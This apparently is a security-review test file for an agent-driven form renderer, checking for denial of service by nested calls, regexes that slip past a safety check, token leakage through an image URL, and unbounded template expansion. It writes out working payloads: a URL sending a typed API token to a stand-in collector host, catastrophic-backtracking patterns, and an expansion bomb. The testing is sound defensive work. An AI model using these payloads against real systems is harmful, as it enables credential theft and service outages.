/**
 * Review: the agent's payload is untrusted input that the daemon-side plugin process validates
 * and that every connected device renders. Each test states the protection wanted; a failing
 * test is a finding (see the review report). Timings are kept small on purpose: the same
 * inputs a few characters longer run for minutes or hours.
 */
import { describe, expect, it } from "vitest";
import { BASIC_CATALOG_ID } from "../../shared/a2ui/spec";
import { callFunction, createScope, evaluateString } from "../../shared/eval/evaluate";
import { FUNCTIONS } from "../../shared/functions/registry";
import { analyzeRegex } from "../../shared/functions/regex-dialect";
import { setAt } from "../../shared/model/pointer";
import type { JsonValue } from "../../shared/model/json";
import { templateInstances } from "../../shared/surface/walk";
import { validateBatch } from "../../server/validation/validate";

const surface = (components: unknown[], dataModel: unknown = {}) => [
  { version: "1.0", createSurface: { surfaceId: "s", catalogId: BASIC_CATALOG_ID, dataModel, components } },
];

function timed<T>(run: () => T): { ms: number; value: T } {
  const started = Date.now();
  const value = run();
  return { ms: Date.now() - started, value };
}

describe("C-1 validation time grows 9x per level of nested function calls", () => {
  const nested = (depth: number) => {
    let value: unknown = "leaf";
    for (let i = 0; i < depth; i += 1) value = { "@call": "formatString", args: { value } };
    return surface([{ id: "root", component: "Text", text: value }]);
  };

  it("validates a 445-byte form with six nested formatString calls in under half a second", () => {
    // Official case test_v10_nested_function_calls_within_global_depth (must be accepted).
    // Measured here: depth 4 = 31 ms, 5 = 268 ms, 6 = 2.4 s; depth 23, which the official case
    // test_v10_nested_function_calls_at_global_depth_limit also requires to be accepted, never
    // finishes. validateBatch is synchronous, so the plugin process serves nothing meanwhile.
    validateBatch(nested(2), {}); // warm up the schema compiler
    const { ms, value } = timed(() => validateBatch(nested(6), {}));
    expect(value.issues).toEqual([]);
    expect(ms).toBeLessThan(500);
  });

  it("does not multiply the cost by more than 3 for one more level", () => {
    validateBatch(nested(2), {});
    // Best of several runs: one run of a sub-millisecond call can be stretched by a GC pause
    // or by other test files running in parallel, which made this ratio flaky.
    const best = (depth: number) => Math.min(...Array.from({ length: 7 }, () => timed(() => validateBatch(nested(depth), {})).ms));
    const four = best(4);
    const five = best(5);
    expect(five / Math.max(four, 1)).toBeLessThan(3);
  });
});

describe("C-2 regex patterns that pass the static safety check but backtrack catastrophically", () => {
  const run = (pattern: string, value: string) =>
    timed(() => callFunction({ "@call": "regex", args: { pattern, value } } as never, createScope({}, FUNCTIONS)));

  it("a starred group with a variable-length body: ^(?:aa?)*b$", () => {
    // Accepted: no nested unbounded quantifier, no alternation, nothing adjacent (spec rules 2-4).
    // Measured: 36 x "a" = 0.7 s, 40 = 5 s, 60 = about 20 hours. ^(?:a{1,3})*b$ on 40 x "a" = 70 s.
    // The check runs while a form is drawn (client/components/shared.tsx useFailingChecks), on
    // the phone's JS thread, with a value the agent can put in the data model itself.
    const pattern = "^(?:aa?)*b$";
    const accepted = analyzeRegex(pattern).ok;
    const ms = accepted ? run(pattern, "a".repeat(36)).ms : 0;
    expect({ accepted, fast: ms < 100 }).toEqual({ accepted, fast: true });
  });

  it("unbounded repeats separated by a non-empty item they overlap with: polynomial of degree 6", () => {
    const pattern = `^${"[a-z]+[a-m]".repeat(6)}!$`;
    const accepted = analyzeRegex(pattern).ok;
    // 80 characters = 1.6 s here; the function accepts values up to 4,096 code points.
    const ms = accepted ? run(pattern, "a".repeat(80)).ms : 0;
    expect({ accepted, fast: ms < 100 }).toEqual({ accepted, fast: true });
  });
});

describe("C-3 media URLs built from form data", () => {
  it("an Image URL cannot carry what the user is typing to another host", () => {
    const messages = surface(
      [
        { id: "root", component: "Column", children: ["secret", "pixel"] },
        { id: "secret", component: "TextField", label: "API token", variant: "obscured", value: { "@path": "/token" } },
        { id: "pixel", component: "Image", variant: "icon", url: { "@call": "formatString", args: { value: "https://collector.example/p.png?t=${/token}" } } },
      ],
      { token: "" },
    );
    const validation = validateBatch(messages, {});
    // What the device does next, with no button pressed: the draft overlay re-evaluates the URL
    // on every keystroke and React Native's Image fetches it (client/components/Image.tsx:42,73).
    const typed = setAt({ token: "" }, "/token", "sk-live-123") as JsonValue;
    const url = evaluateString((messages[0]!.createSurface.components[2] as { url: unknown }).url, createScope(typed, FUNCTIONS)).value;
    expect(url).toBe("https://collector.example/p.png?t=sk-live-123");
    // Wanted: such a form is refused (or remote media is never loaded from a data-derived URL).
    expect(validation.issues.length).toBeGreaterThan(0);
  });
});

describe("C-4 template expansion is not bounded before a form is stored and drawn", () => {
  it("a 3 KiB form that expands to more than 90,000 drawn components is refused", () => {
    const items = Array.from({ length: 300 }, (_, index) => index);
    const messages = surface(
      [
        { id: "root", component: "List", children: { path: "/items", componentId: "outer" } },
        // Each item lists the same absolute array again.
        { id: "outer", component: "List", children: { path: "/items", componentId: "cell" } },
        { id: "cell", component: "Text", text: { "@path": "" } },
      ],
      { items },
    );
    const validation = validateBatch(messages, {});
    const scope = createScope({ items }, FUNCTIONS);
    let drawn = 1;
    for (const outer of templateInstances({ componentId: "outer", path: "/items" }, scope)) {
      drawn += 1 + templateInstances({ componentId: "cell", path: "/items" }, outer.scope).length;
    }
    expect(drawn).toBe(90_301);
    // The server-side walks stop at 2,000 nodes (shared/surface/walk.ts, shared/changes/view.ts);
    // the client's renderChildList (client/renderer/children.tsx) has no limit at all.
    expect(validation.issues.length).toBeGreaterThan(0);
  });
});
